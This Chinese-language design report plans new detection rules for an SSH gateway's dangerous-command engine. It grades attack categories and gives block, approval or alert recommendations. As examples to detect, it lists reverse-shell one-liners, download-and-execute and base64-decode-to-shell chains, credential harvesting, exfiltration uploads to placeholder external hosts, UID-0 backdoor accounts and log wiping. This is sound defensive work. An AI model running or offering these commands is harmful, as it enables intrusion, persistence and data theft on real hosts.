# SSH 危险操作拦截 / 告警规则补充梳理报告

- 日期：2026-12-24
- 范围：`ssh-mcp-gateway` 的 SSH 危险命令规则引擎（命令下发前对原始命令文本做匹配）
- 基线：现有 14 条内置规则（`src/policy.rs`，全部默认「人工审批」动作）+ 自定义关键字 / 正则规则
- 说明：本报告只做规则设计前的梳理，不产出具体正则、规则配置或代码

**关于动作的提前说明**：当前规则引擎只有两种动作 —— `block`（直接阻止）与 `approval`（生成审批单，管理员批准后执行原命令），**没有独立的「告警」动作**。本报告中的「告警」指放行并记录审计 / 推送通知、不阻断执行；若采纳，需要先扩展动作类型（或在审计告警通道上实现）。另外，现有内置规则默认全部为审批，而本报告建议对部分入侵特征明确的行为直接拦截，这需要同步调整规则的默认动作策略。

---

## 0. 结论摘要

1. **现有 14 条规则偏「破坏性 / 可用性」**（rm、mkfs、dd、关机、fork 炸弹、停关键服务、清日志等），对**入侵链**覆盖很薄：下载执行只覆盖了 `curl|bash` 单条管线，没有落地后执行、编码执行、反向 Shell、持久化、凭据读取、数据外传、横向移动、隧道与资源耗尽。
2. **真正适合「拦截」的，是语义几乎没有歧义的入侵行为**：下载并执行、解码后进解释器、反弹 Shell、写 `authorized_keys` / 弱化 sshd、系统级持久化后门、批量收集凭据、外传敏感数据、清空审计与日志。这些正常运维几乎不会命中。
3. **运维高频操作更适合「人工确认」或「仅告警」**：普通下载、`sudo`、服务重启、容器操作、包安装、防火墙开端口。若一律拦截，规则很快会被管理员整体关停，反而失去防护。
4. **应按「组合语义」而不是单一关键字判定**：单独 `curl -O`、`chmod +x`、`./x`、`systemctl restart`、`sudo` 都正常；"下载 → 赋权 → 执行"、"读取敏感文件 → 打包 → 外发"、"写 cron / systemd 且内容含下载执行"才是高风险信号。
5. **规则是纵深防御的一层，不是沙箱**：它只看网关下发的那一条命令文本，对脚本内部行为、交互式会话、协议级文件传输、编码混淆与包装命令存在明确盲区（见第 8 节）。

---

## 1. 风险等级与建议动作

| 等级 | 判定标准 | 建议默认动作基线 |
| --- | --- | --- |
| 严重（Critical） | 可直接导致主机失陷、持久化后门、凭据大规模泄露、不可逆的系统/数据破坏，或攻击链中几乎无正常业务语义的环节 | **拦截**（生产 / 核心环境），非生产可按环境降级为人工确认 |
| 高（High） | 可导致业务中断、数据外传、横向移动、安全控制失效，或为入侵链的关键前置/后续步骤 | **人工确认**为主；其中歧义明显的子场景用告警，少数确定性高的子场景用拦截 |
| 中（Medium） | 变更面广、会放大风险，但正常运维出现频繁 | **告警**为主，敏感变体升级为人工确认 |
| 低（Low） | 单独看是常规操作，只有在上下文异常时才具有信号价值 | **仅告警 / 审计观察**，不阻断 |

动作语义：

- **拦截**：命中即拒绝，不发送到主机，不生成审批单。
- **人工确认**：不执行，生成审批单；管理员批准后由网关执行原命令，超时自动拒绝。
- **告警**：放行并执行，同时记录审计 / 推送通知；不建议用于破坏性或入侵性行为。

---

## 2. 总览表

| 编号 | 操作类别 | 等级 | 建议动作 | 与现有规则的关系 |
| --- | --- | --- | --- | --- |
| C1 | 远程脚本「落地后执行」（下载 → 赋权 → 运行） | 严重 | 拦截 / 人工确认 | 补齐 `pipe_shell` 未覆盖部分 |
| C2 | 编码 / 混淆后执行 | 严重 | 拦截（解码→解释器组合） | 新增 |
| C3 | 反向 Shell / 反弹连接 | 严重 | 拦截 | 新增 |
| C4 | 凭据与密钥批量收集 | 严重 | 人工确认 / 拦截 | 新增 |
| C5 | SSH 访问控制持久化（authorized_keys / sshd 弱化） | 严重 | 拦截 | 新增 |
| C6 | 系统级持久化后门（cron / systemd / 账号 / SUID） | 严重 | 拦截 / 人工确认 | 补齐 `account_privilege`、`crontab_wipe` 盲区 |
| H1 | 文件下载与落地（不执行）、传输工具调用 | 高 | 告警 / 人工确认 | 新增（`pipe_shell` 只覆盖管道执行） |
| H2 | 数据外传（Exfiltration） | 高 | 人工确认 / 拦截 | 新增 |
| H3 | 权限提升与提权面扩大 | 高 | 人工确认 / 告警 | 扩展 `account_privilege` 思路 |
| H4 | 容器 / 虚拟化 / 集群高危操作 | 高 | 拦截 / 人工确认 | 新增 |
| H5 | 业务数据删除与存储破坏 | 高 | 人工确认 | 扩展 `rm_rf_system_root` 等 |
| H6 | 业务服务中断与进程误杀 | 高 | 人工确认 / 告警 | 扩展 `critical_service_stop` |
| H7 | 远程执行与横向移动（从受管主机再跳） | 高 | 人工确认 | 新增 |
| H8 | 隧道与端口转发 | 高 | 人工确认 / 告警 | 新增 |
| H9 | 审计 / 安全机制绕过与痕迹清理 | 高 | 拦截 / 告警 | 扩展并升级 `log_tamper` |
| H10 | 资源耗尽 / 拒绝服务 | 高 | 拦截 / 人工确认 | 扩展 `fork_bomb` |
| H11 | 内核、引导与信任库篡改 | 高 | 拦截 / 人工确认 | 新增 |
| H12 | 防火墙与安全策略放宽 | 高 | 人工确认 / 告警 | 扩展 `firewall_flush` |
| M1 | 软件包与依赖变更 | 中 | 告警 / 人工确认 | 新增 |
| M2 | 配置漂移类变更 | 中 | 告警 | 新增 |
| M3 | 通过合法工具隐式执行 | 中 | 告警 / 人工确认 | 新增（绕过检测重点） |
| M4 | 批量、循环与并行（风险放大） | 中 | 告警 / 升级处理 | 新增 |
| M5 | 账号与组日常管理 | 中 | 告警 / 人工确认 | 扩展 `account_privilege` |
| L1 | 只读侦察与信息枚举 | 低 | 仅告警（聚合） | 新增 |
| L2 | 上下文与元数据信号 | 低 | 告警 / 风险加权 | 新增（非命令级） |

---

## 3. 严重（Critical）— 建议默认拦截

### C1 远程脚本「落地后执行」（下载 → 赋权 → 运行）

- **典型命令特征**：
  - 下载到磁盘再执行：`curl -fsSL URL -o /tmp/a.sh && bash /tmp/a.sh`、`wget -q URL -O /tmp/a && chmod +x /tmp/a && /tmp/a`、`curl URL > a.sh; sh a.sh`
  - 进程替换 / 求值：`bash <(curl -fsSL URL)`、`source <(wget -qO- URL)`、`eval "$(curl -fsSL URL)"`、`. <(curl -s URL)`
  - 解释器内联下载执行：`python3 -c "import urllib.request;exec(urllib.request.urlopen('URL').read())"`、`node -e "...http.get...eval..."`、`perl -MLWP::Simple -e '...'`、`ruby -ropen-uri -e '...'`、`php -r '...file_get_contents...'`
  - Windows 目标：`powershell -c "irm URL | iex"`、`powershell -enc <base64>`、`certutil -urlcache -f URL x.exe && x.exe`、`bitsadmin /transfer ...`、`mshta http://...`
  - 包装变体：`curl ... | sudo -E bash -`、`| env bash`、`| xargs -0 bash`、`| busybox sh`
- **可能影响**：以当前账号（多为 root 或部署账号）权限任意代码执行；供应链投毒、挖矿、勒索、后门驻留；窃取本机凭据与配置。
- **建议规则动作**：**拦截**（生产 / 核心环境默认）；一般环境可降级为人工确认。下载源为已登记的内部可信制品源、且带版本固定 / 哈希校验时，可降级为人工确认或按白名单放行；"任意 URL 直接执行"不应提供通用放行。
- **误报注意点**：官方 / 厂商安装脚本（Docker、NodeSource、rustup、监控 Agent、集群初始化）、CI 部署脚本、批量初始化时拉取内网制品库并执行，都是高频合法场景。建议识别可信源与校验行为，并支持按环境 / 主机标签 / 令牌放行；培训与文档需强调"安装脚本一律走审批"。
- **现有覆盖**：`builtin.pipe_shell` 只覆盖 `curl/wget ... | sh/python/...` 的单条管线，未覆盖落地执行、进程替换、`eval`、解释器内联下载与 Windows 写法。

### C2 编码 / 混淆后执行

- **典型命令特征**：
  - 解码后进解释器：`echo <b64> | base64 -d | sh`、`| base64 --decode | bash`、`| xxd -r -p | sh`、`| openssl enc -d -aes-256-cbc -k ... | bash`、`| gunzip | sh`、`| rev | sh`
  - 求值嵌套：`eval "$(echo ... | base64 -d)"`、`bash -c "$(echo ... | base64 -d)"`、`sh -c "$(printf '\x...')"`、`python3 -c "exec(__import__('base64').b64decode('...'))"`、`python3 -c "exec(bytes.fromhex('...'))"`
  - 文本混淆：`$IFS` / `${IFS}` 代替空格、变量拼接 `a=cu;b=rl;$a$b ...`、引号拆分 `c'u'rl`、反斜杠续行、通配符 `/b?n/sh`、`${PATH:0:1}` 拼斜杠
  - 多行 / heredoc：`sh <<'EOF' ... EOF`、`bash -s < <(...)`
- **可能影响**：绕过关键字规则；载荷对审计与复核人员不可读；执行任意代码。
- **建议规则动作**：**拦截**确定性高的「解码器输出 → shell / 解释器 / eval」链路；`sh <<EOF` 需看内容，含下载、解码、网络特征时拦截；单独的 base64 编解码落地到文件只告警。变量 / 引号 / 通配符混淆很难靠单条规则稳定识别，属于检测难点，应尽量在组合层面覆盖。
- **误报注意点**：证书、配置、密钥的 base64 解码落地非常常见（`base64 -d > ca.crt`、`echo $KUBECONFIG | base64 -d > config`），不能拦截；发布脚本用 `sh <<EOF` 传参也是正常用法；`python -c` 解析 JSON 不应命中——关键看是否同时出现「解码 + 执行 / 网络」。
- **现有覆盖**：无。

### C3 反向 Shell / 反弹连接

- **典型命令特征**：
  - Bash 设备文件：`bash -i >& /dev/tcp/1.2.3.4/4444 0>&1`、`sh -i >& /dev/udp/IP/PORT 0>&1`、`exec 5<>/dev/tcp/IP/PORT; cat <&5 ...`
  - Netcat 系：`nc -e /bin/sh IP PORT`、`ncat -e /bin/bash`、`nc -c /bin/sh`、`busybox nc -e /bin/sh`
  - FIFO 串接：`mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc IP PORT > /tmp/f`
  - Socat：`socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:IP:PORT`、`socat TCP:IP:PORT EXEC:/bin/sh`
  - 解释器一句话：`python3 -c 'import socket,subprocess,os;s=socket.socket(...);...'`、`perl -e 'use Socket;...'`、`php -r '$sock=fsockopen(...);exec(...)'`、`ruby -rsocket -e '...'`
  - 其他：`telnet IP PORT | /bin/sh | telnet IP PORT2`、`openssl s_client -connect IP:PORT -quiet | /bin/sh`
- **可能影响**：攻击者获得交互式 Shell，后续所有操作绕过网关审计；建立隐蔽 C2 通道、横向移动、植入后门。
- **建议规则动作**：**拦截**（歧义最低、最应硬拦的一类）。
- **误报注意点**：`nc -zv host port`、`telnet host port`、`socat - TCP:host:port` 做端口连通性测试或临时调试很常见，但都没有"交互式 shell + 网络双向重定向 / `-e` / `exec:`"的组合；监控脚本偶尔用 `/dev/tcp/host/port` 做健康检查，应按令牌或主机白名单放行，或仅告警。判定核心是组合而非单独的 `nc` / `telnet`。
- **现有覆盖**：无。

### C4 凭据与密钥批量收集

- **典型命令特征**：
  - 单点读取：`cat /etc/shadow`、`cat /root/.ssh/id_rsa`、`cat ~/.ssh/id_ed25519`、`cat /etc/ssh/ssh_host_*_key`、`cat ~/.aws/credentials ~/.kube/config ~/.docker/config.json ~/.netrc ~/.git-credentials`、`cat /etc/kubernetes/admin.conf`、`cat ~/.pgpass`
  - 批量搜索 / 打包：`tar czf /tmp/k.tgz /root/.ssh /home/*/.ssh`、`find / -name "id_rsa" -o -name "*.pem" -o -name "*.key" -o -name ".env"`、`grep -rIl -E "password|secret|api[_-]?key|token" /opt /srv /etc`、`find / -name "*.kdbx"`
  - 环境与运行时：`env` / `printenv`（含密钥时）、`cat /proc/<pid>/environ`、`docker inspect`（Env 字段）、`kubectl get secret -o yaml`、`systemctl show <unit> -p Environment`、`aws configure list`
  - 历史与配置：`cat ~/.bash_history`、`grep -i pass ~/.bash_history`、`cat /etc/my.cnf`
- **可能影响**：凭据泄露导致横向移动、提权、访问云资源与数据库；批量打包通常是外传的前一步。
- **建议规则动作**：**人工确认**（读取最敏感单点：`/etc/shadow`、SSH 私钥、云凭据、集群管理员配置）；**拦截或人工确认**（批量打包 / 全盘搜索密钥、`tar` 多个敏感目录）；**告警**（`env` / 历史命令读取、单条 `grep` 搜索）。
- **误报注意点**：合规扫描、证书与密钥部署 / 备份、密钥过期巡检、应用排障读 `env`、配置审计类 `grep password` 都是合法场景。判定应依赖目标路径敏感度、是否递归全盘 / 打包，以及是否与后续外发组合（C4 + H2）。
- **现有覆盖**：无。

### C5 SSH 访问控制持久化

- **典型命令特征**：
  - 写 `authorized_keys`：`echo "ssh-ed25519 AAAA..." >> ~/.ssh/authorized_keys`、`cat /tmp/id.pub >> /root/.ssh/authorized_keys`、`tee -a ~/.ssh/authorized_keys`、`sed -i ... authorized_keys`、写入 `authorized_keys2`
  - 弱化 sshd：`sed -i 's/^#\?PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config`、`echo "PasswordAuthentication yes" >> /etc/ssh/sshd_config`、`PermitEmptyPasswords yes`、`AuthorizedKeysFile /tmp/keys`、`StrictModes no`、`PermitTunnel yes`、`GatewayPorts yes`、`UsePAM no`、新增 `Match User` / `AllowUsers`
  - 旁路与调试后门：写 `~/.ssh/rc`、`/etc/ssh/sshrc`、`/etc/pam.d/sshd`、`sshd -o PermitRootLogin=yes -p 2222`
- **可能影响**：攻击者写入自己的公钥或开启 root / 口令登录，形成持久化后门；之后的访问完全绕过网关纳管与审计。
- **建议规则动作**：**拦截**（`authorized_keys` 追加 / 写入、sshd 安全项弱化、`sshrc` / `~/.ssh/rc`、`sshd -o` 调试后门）；**人工确认**（修改 sshd_config 其他项、变更监听端口）；**告警**（读取 / 备份 `authorized_keys`）。
- **误报注意点**：发布 / 初始化脚本写入 CI 部署公钥、堡垒机或 SSO 接入时批量下发 sshd 配置、基线加固脚本改写配置都合法。建议区分公钥来源（已登记的部署公钥 / 托管平台）与"追加未知密钥"、是否开启弱认证，并对 sshd 配置变更要求填写审批说明。
- **现有覆盖**：无（`account_privilege` 不涉及 `authorized_keys` 与 sshd 配置）。

### C6 系统级持久化后门

- **典型命令特征**：
  - 计划任务：`echo "* * * * * curl ... | sh" > /etc/cron.d/x`、`echo "... | bash" >> /var/spool/cron/root`、向 `/etc/cron.hourly|daily|weekly` 写入、`at now + 1 minute`、`systemd-run --on-active=...`
  - 服务与启动：新增 `.service` / `.timer` 到 `/etc/systemd/system`、`~/.config/systemd/user`、写 `/etc/rc.local`、`/etc/init.d/` 脚本、`update-rc.d` / `chkconfig --add`、`systemctl edit --full` 含执行载荷
  - Shell / 链接器劫持：追加到 `/etc/profile.d/*.sh`、`~/.bashrc`、`~/.bash_profile`、`~/.zshrc`；写 `/etc/ld.so.preload`、`/etc/ld.so.conf.d/*.conf`、`/etc/environment` 加入 `LD_PRELOAD`
  - 账号与权限后门：`useradd -o -u 0 -g 0 backdoor`、`echo 'backdoor::0:0::/root:/bin/sh' >> /etc/passwd`、`echo 'x:$6$...:0:0::/root:/bin/bash' >> /etc/shadow`、`echo 'user ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers.d/x`、`echo 'user ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers`、`chmod 4755 /tmp/x`、`setcap cap_setuid+ep /tmp/x`
- **可能影响**：重启或重新登录后仍保持控制权；账号后门绕过认证；SUID / setcap 提供本地提权；动态链接器劫持影响所有进程。
- **建议规则动作**：**拦截**（写入 cron / systemd / rc.local / profile / `ld.so.preload` 且内容含下载、解码、网络、shell 重定向特征；UID 0 重复账号；直接写 sudoers；写入 SUID / setcap）；**人工确认**（普通 cron / systemd 新增、普通 `useradd`、profile 修改）。
- **误报注意点**：发布流水线注册 systemd 服务、运维添加健康检查定时任务、镜像初始化写 `rc.local` / profile、安装监控 Agent、正常 `useradd`。应看"写入内容是否含执行特征"与"目标路径 + 追加未知内容"的组合；`/etc/passwd`、`/etc/shadow` 的合法编辑通常通过 `vipw`、`useradd`、`chpasswd`（`chpasswd` 已在现有规则中）。
- **现有覆盖**：`crontab_wipe` 只覆盖清空计划任务；`account_privilege` 覆盖 `userdel` / `passwd root` / `visudo` / `usermod` 加入 sudo 组，未覆盖新增计划任务、`/etc/sudoers.d` 直接写入、UID 0 账号与 SUID。

---

## 4. 高（High）— 建议人工确认为主，部分告警或拦截

### H1 文件下载与落地（不直接执行）、传输工具调用

- **典型命令特征**：`curl -O/-o/-sSL`、`wget URL`、`scp src dst`、`rsync -avz src dst`、`sftp` / `lftp`、`git clone`、`svn co`、`aws s3 cp/sync`、`ossutil cp`、`aria2c`、`nc -l > file`、`python3 -m http.server`（对外提供下载 / 暴露目录）、`curl -F "file=@"`（上传，见 H2）
- **可能影响**：未校验的二进制 / 脚本进入主机（常成为 C1 的前一步）；把数据带出；大文件占满磁盘；供应链风险。
- **建议规则动作**：**告警**（普通下载落地，尤其是 `/tmp`、`/var/tmp`、`/dev/shm` 等常见投递目录）；**人工确认**（下载到可执行目录、下载可执行 / 压缩文件并赋权、`scp` / `rsync` 指向非内网地址、`http.server`、`nc -l` 对外提供文件）。
- **误报注意点**：部署拉取安装包与制品、`curl` 调内部 API 与健康检查、日志采集组件、上传备份到对象存储。纯下载 / `curl` 使用频率极高，**不能默认拦截**；只在"下载到临时或可执行目录 + 后续执行"或"出站到非白名单地址"时升级。
- **现有覆盖**：无（`pipe_shell` 只覆盖下载后直接管道执行）。

### H2 数据外传（Exfiltration）

- **典型命令特征**：
  - 上传命令：`curl -F "file=@/etc/passwd" http://外网/`、`curl -X POST --data-binary @db.sql http://外网/`、`curl -T /data/a.tar.gz ftp://外网/`、`wget --post-file=/data/a.tar.gz http://外网/`、`scp` / `rsync` 到公网主机、`sftp put`、`nc 外网IP < file`、`tar czf - /data | nc 外网IP PORT`、`base64 file | curl -d @- ...`
  - 中转 / 临时服务：上传到 pastebin 或文件中转站（transfer.sh、0x0.st、file.io、pastebin.com、gofile.io 等）、`python3 -m http.server` 暴露目录、`ngrok` / `frp` 暴露本地端口、`ssh -R` 反向转发
  - 外联：`nc -l` 监听、`socat tcp-listen`、`telnet` / `ftp` 出站
- **可能影响**：客户数据、数据库导出、配置与密钥泄露；合规事件；成为数据外泄通道。
- **建议规则动作**：**人工确认**（敏感目录 / 大文件出站到非内网地址；上传到临时文件中转服务）；**拦截**（对常见公网文件中转域的 POST 上传，或 `tar/zip | base64 | curl/nc` 这类明显外传组合）；**告警**（一般出站连接、外网目标）。
- **误报注意点**：备份到对象存储、异地机房同步、日志上报、制品上传。需区分目标是否为内网 / 白名单域名与源是否为敏感目录；硬编码域名容易失效（短链、IP 直连），建议以"外网目标 + 上传动作"为主体，敏感目录为加权。
- **现有覆盖**：无。

### H3 权限提升与提权面扩大

- **典型命令特征**：`sudo -i`、`sudo su -`、`su -`、`su root`、`sudo <cmd>`（前缀）、`sudo -u <user>`、`pkexec`、`chmod u+s` / `chmod 4755`、`setcap`、`getcap -r /`、`setfacl -m`、`usermod -aG docker|lxd|disk|shadow|root|wheel`、`gpasswd -a`、`newgrp`、`sudo -l`、直接编辑 `/etc/sudoers`、`echo ... >> /etc/sudoers`
- **可能影响**：权限扩大；加入 `docker` / `lxd` / `disk` 组等同宿主 root；SUID / setcap 后门；本地提权。
- **建议规则动作**：**人工确认**（加入特权组 `docker` / `lxd` / `disk` / `shadow` / `root`、设置 SUID 或 setcap、直接写 sudoers、`su -` / `sudo -i` 交互切 root）；**告警**（`sudo -l`、`getcap -r /` 等枚举）；普通 `sudo <cmd>` 应剥离前缀后按内层命令判定，不单独告警。
- **误报注意点**：运维几乎所有系统命令都带 `sudo`；`sudo -u app` 执行应用命令、发布脚本、重启服务都很常见。`sudo` 本身不能作为拦截条件，否则等于停用网关。
- **现有覆盖**：`account_privilege` 覆盖 `usermod` 加入 sudo / wheel / root 组，未覆盖 `docker` / `lxd` / `disk` / `shadow` 组、SUID、setcap、`sudo -i` / `su -`。

### H4 容器 / 虚拟化 / 集群高危操作

- **典型命令特征**：
  - 特权与宿主挂载：`docker run --privileged`、`--pid=host`、`--net=host`、`--ipc=host`、`--uts=host`、`-v /:/host`、`-v /etc:/etc`、`-v /var/run/docker.sock:/var/run/docker.sock`、`--cap-add=SYS_ADMIN|SYS_PTRACE|NET_ADMIN`、`--device=/dev/sda`
  - 宿主命名空间：`nsenter -t 1 -m -u -i -n -p`、`chroot /host`、`unshare`、`docker exec` 进入特权容器
  - 破坏性：`docker rm -f $(docker ps -aq)`、`docker system prune -a --volumes`、`docker volume rm`、`docker network rm`、`docker swarm leave --force`、`kubectl delete ns|pvc|pv|node|deployment --all`、`kubectl delete --all`、`kubectl drain --delete-emptydir-data`、`helm uninstall`、`kubeadm reset`、`crictl rmp`、`ctr images rm`
  - 镜像投递：`docker load <`、`ctr -n k8s.io images import`、`docker pull` 非常规仓库
- **可能影响**：容器逃逸等价于宿主 root；集群级服务中断；数据卷 / 持久卷丢失；恶意镜像进入生产。
- **建议规则动作**：**拦截**（`--privileged`、宿主机根目录或关键目录挂载、`docker.sock` 挂载、`nsenter -t 1`、对宿主的 `chroot`）；**人工确认**（批量删除 / 清理 `--volumes`、`drain`、`delete --all`、`kubeadm reset`、生产 `helm uninstall`、`docker load` 未知镜像）；**告警**（单容器 `rm -f`、`restart`、`--net=host`、镜像清理）。
- **误报注意点**：部署与调试常用 `docker run`、`--net=host`（监控、网络插件）、CI Runner、节点上由 kubelet 拉起的插件容器本身；K8s 运维常规 `kubectl apply` / `rollout`；`kubectl get` / `describe` / `logs` / 排障 `exec` 是只读或排障。应按命名空间 / 集群上下文 / 是否生产区分，注意 `--net=host` 与 `--privileged` 的严重程度不同。
- **现有覆盖**：无。

### H5 业务数据删除与存储破坏（补充现有规则）

- **典型命令特征**：`rm -rf /data`、`rm -rf /opt/app`、`rm -rf /var/lib/mysql`、`rm -rf /srv/*`、`rm -rf ~`、业务目录下 `rm -rf ./*`、`find /data -name "*.log" -delete`、`find / -type f -mtime +7 -delete`、`rm -rf $DIR/*`（目标为变量）、`shred -u`、`truncate -s 0 big.db`、`for f in ...; do > $f; done`、`rsync -a --delete empty/ /data/`、`rsync --delete` 配合错误源路径、`fdisk` / `parted` / `sgdisk`、`lvremove` / `vgremove`、`mdadm --stop|--zero-superblock`、`zpool destroy`、`mount -o remount,ro /`、`chattr -R -i`
- **可能影响**：业务数据、数据库不可逆丢失，节点不可用；`rsync --delete` 空源覆盖是经典事故。
- **建议规则动作**：**人工确认**（业务 / 数据目录递归删除、数据库数据目录、全盘 `find -delete`、`rsync --delete`、分区 / LVM / RAID 操作、`rm -rf` 目标为变量或 `*`）；**告警**（临时目录、缓存、构建产物清理）。
- **误报注意点**：清理 `/tmp`、`/var/cache`、构建目录（`target`、`node_modules`、`dist`）、发布前清理旧版本、日志轮转。业务目录清单因主机而异，不能只靠通用目录表；变量目标静态不可知时，建议对"含 `rm -rf` 且目标非安全前缀"统一走审批提示。
- **现有覆盖**：`rm_rf_system_root` 只匹配根目录和 `/etc`、`/usr`、`/var` 等系统目录，不覆盖 `/data`、`/opt`、`/srv`、`/var/lib/*` 等业务数据目录，也不覆盖 `find -delete`、`rsync --delete`、`truncate` / `shred`、分区 / LVM。

### H6 业务服务中断与进程误杀（补充现有规则）

- **典型命令特征**：`systemctl stop|restart|disable` 业务服务与数据服务（`mysql` / `mysqld` / `postgresql` / `redis` / `mongod` / `elasticsearch` / `kafka` / `nginx` / `haproxy` / `docker` / `containerd` / `kubelet` / `keepalived` / 自研 unit）、`service <name> stop`、`pkill -9 -f java|python|node|nginx`、`killall java`、`kill -9 $(pgrep -f ...)`、`kill <主进程 PID>`、`supervisorctl stop all`、`pm2 stop all|delete all`、`docker stop $(docker ps -q)`、`docker kill`、`docker compose down -v`、`kubectl scale deploy --replicas=0`
- **可能影响**：业务中断；数据库非正常关闭导致数据损坏；主从切换 / 脑裂；负载均衡雪崩。
- **建议规则动作**：**人工确认**（数据类、核心业务、容器运行时、编排组件的 `stop` / `disable` / `kill`、批量停进程、`compose down -v`、副本数清零）；**告警**（无状态服务 `restart` / `reload`、单进程重启）。
- **误报注意点**：发布重启、升级维护、滚动发布、恢复时杀僵死进程；`systemctl restart <app>` 极常见。应区分 `reload` 与 `restart`；`pkill -f` 模式本身宽泛（误杀风险也是真实隐患），但正常使用频率高，单独出现时以告警为主，与"停关键服务"组合时升级。
- **现有覆盖**：`critical_service_stop` 只列举 `sshd`、`network` / `NetworkManager`、`firewalld` / `ufw` / `iptables` / `nftables`、`auditd`、`rsyslog`，不覆盖业务与数据服务、`pkill -f`、`supervisorctl`、`pm2`、`compose down` 等。

### H7 远程执行与横向移动（从受管主机再跳）

- **典型命令特征**：`ssh user@host 'cmd'`、`ssh -o StrictHostKeyChecking=no`、`sshpass -p ... ssh ...`、`ssh -i key user@host`、`scp` / `rsync user@other:/path`、`ansible -m shell|command`、`ansible-playbook`、`pssh` / `clush` / `pdsh`、`kubectl exec`、`docker exec`、`ssh-copy-id`（写对方 `authorized_keys`）、`ssh-keygen` 生成新密钥后分发
- **可能影响**：绕过网关主机边界，后续命令完全不可见；横向移动与跳板化；把公钥分发到其他主机形成信任链。
- **建议规则动作**：**人工确认**（`ssh` / `scp` 到非纳管主机或外网地址、`sshpass` 明文口令、`ssh-copy-id`、`ssh-keygen` 后分发、ansible / pssh 批量远程执行）；**告警**（同环境内到已知主机的 `ssh` / `scp`、`kubectl exec` / `docker exec` 排障）。
- **误报注意点**：跳板机向后端节点做发布、`scp` 分发配置、ansible 批量巡检都是常规操作；命令文本中出现 `ssh` 字样（`ps aux | grep ssh`、`grep ssh /var/log`、`systemctl status sshd`）不是 ssh 调用，需要按命令位置与参数结构判断，并对目标主机做白名单。
- **现有覆盖**：无。

### H8 隧道与端口转发

- **典型命令特征**：`ssh -L 8080:internal:80 user@jump`、`ssh -L 0.0.0.0:3306:db:3306`、`ssh -R 9000:localhost:22 user@ext`、`ssh -D 1080`（SOCKS）、`ssh -N -f`、`ssh -o GatewayPorts=yes`、`socat TCP-LISTEN:4444,fork TCP:target:22`、`chisel client/server`、`frpc` / `frps`、`ngrok`、`autossh`、`sshuttle`、`nc -l -p 4444`、`ncat -l`、`iptables -t nat -A PREROUTING ... -j DNAT`、`stunnel`
- **可能影响**：把内网服务暴露到公网，建立隐蔽 C2 通道，绕过边界防火墙；数据可经隧道外流。
- **建议规则动作**：**人工确认**（`ssh -R` 反向隧道、`ssh -D` SOCKS、`GatewayPorts`、`frp` / `chisel` / `ngrok` / `sshuttle`、DNAT、`nc -l` / `socat` 监听、绑定 `0.0.0.0`）；**告警**（`ssh -L` 绑定 `127.0.0.1` 的临时跳板访问）。
- **误报注意点**：开发者与运维常用 `ssh -L` 连接跳板后的数据库或控制台；`autossh` 用于维持长期隧道；`ssh -N -f -L` 做临时转发。需关注绑定地址是否为 `0.0.0.0` / `*`、转发目标端口是否敏感、是否反向。
- **现有覆盖**：无。

### H9 审计 / 安全机制绕过与痕迹清理（扩展并升级现有 `log_tamper`）

- **典型命令特征**：
  - 日志：`> /var/log/syslog`、`> /var/log/messages`、`truncate -s 0 /var/log/*`、`find /var/log -type f -delete`、`rm -rf /var/log/*`、`rm -f /var/log/secure-*`、`journalctl --vacuum-time=1s`、`rm -rf /var/log/journal/*`、`sed -i '/.../d' /var/log/...`、`echo "" > /root/.bash_history`、`rm -f ~/.bash_history`、`history -w` 覆盖、`cat /dev/null > ~/.bash_history`、`wevtutil cl Security`（Windows）、`Clear-EventLog`
  - 审计与强制访问控制：`auditctl -e 0`、`auditctl -D`、`systemctl stop auditd`、`systemctl mask auditd rsyslog`、`kill -9 <auditd pid>`、`setenforce 0`、`sed -i 's/SELINUX=enforcing/SELINUX=disabled/' /etc/selinux/config`、`systemctl stop apparmor`、`apparmor_parser -R`
  - 会话痕迹：`unset HISTFILE`、`export HISTFILE=/dev/null`、`export HISTSIZE=0`、`unset PROMPT_COMMAND`、`touch -r` 伪造时间戳
- **可能影响**：破坏取证线索，入侵与误操作不可追溯；关闭审计与强制访问控制扩大攻击面。
- **建议规则动作**：**拦截**（清空 / 删除全部或近期日志、停用或屏蔽 `auditd`、`auditctl -e 0` / `-D`、`setenforce 0` 写入配置、`wevtutil cl`）；**告警**（`journalctl --vacuum-*`、`rm ~/.bash_history`、`unset HISTFILE` / `HISTFILE=/dev/null`、`setenforce 0` 临时生效、`clear`）。
- **误报注意点**：日志轮转 / logrotate、磁盘满时清理旧日志（`find /var/log -name "*.gz" -mtime +30 -delete`、`journalctl --vacuum-size=200M`）合法；脚本里设置 `HISTFILE=/dev/null` 用于避免记录敏感命令也较常见（虽然同样掩盖审计，宜告警而非拦截）；`clear` 只是清屏。应区分"清理全部 / 近期活跃日志"与"按年龄 / 大小清理归档日志"。
- **现有覆盖**：`log_tamper`（Medium）只覆盖 `history -c`、重定向清空 `/var/log/auth.log|secure|wtmp|btmp`、`truncate -s 0 /var/log/`、`shred` `/var/log/`、`rm` 少数认证日志；未覆盖 `syslog` / `messages` / `journal`、停审计、`auditctl`、SELinux / AppArmor、`HISTFILE` 绕过与 Windows 事件日志。建议提升到 High，并考虑从审批升级为拦截。

### H10 资源耗尽 / 拒绝服务

- **典型命令特征**：fork 炸弹变体（`bomb(){ bomb|bomb& }; bomb`）、`while true; do (sleep 1 &) ; done`、`while :; do curl ... & done`、`for i in {1..1000}; do dd if=/dev/zero of=/tmp/f$i bs=1M & done`、`dd if=/dev/zero of=/dev/shm/x bs=1M count=...`、`cat /dev/zero > /tmp/x`、`yes > /tmp/x`、`fallocate -l 100G /data/x`、`truncate -s 500G /var/log/x`、`stress` / `stress-ng --cpu 0 --io 0 --vm 0`、`seq 1000000 | xargs -P 100 -I{} ...`、`openssl speed`、超大目录 `chmod -R`、全盘 `find` + 校验
- **可能影响**：CPU、内存、磁盘、句柄或带宽耗尽，主机无响应，数据库与日志故障，可能影响同宿主其他实例。
- **建议规则动作**：**拦截**（fork 炸弹及变体、向 `/dev/shm` 或 `/dev/zero` 写文件、`/dev/urandom > file`）；**人工确认**（大额 `fallocate` / `truncate`、`stress` 类压测、明显无限循环的后台任务）；**告警**（全盘 `find` / `du`、超高并发循环）。
- **误报注意点**：压测（应有维护窗口审批）、测试数据生成、`dd` 写普通文件做预热 / 备份、`find / -name` 排查很常见。量级阈值难以静态判断，宁可只对可识别的"无限 / 超过合理量级"特征处理。
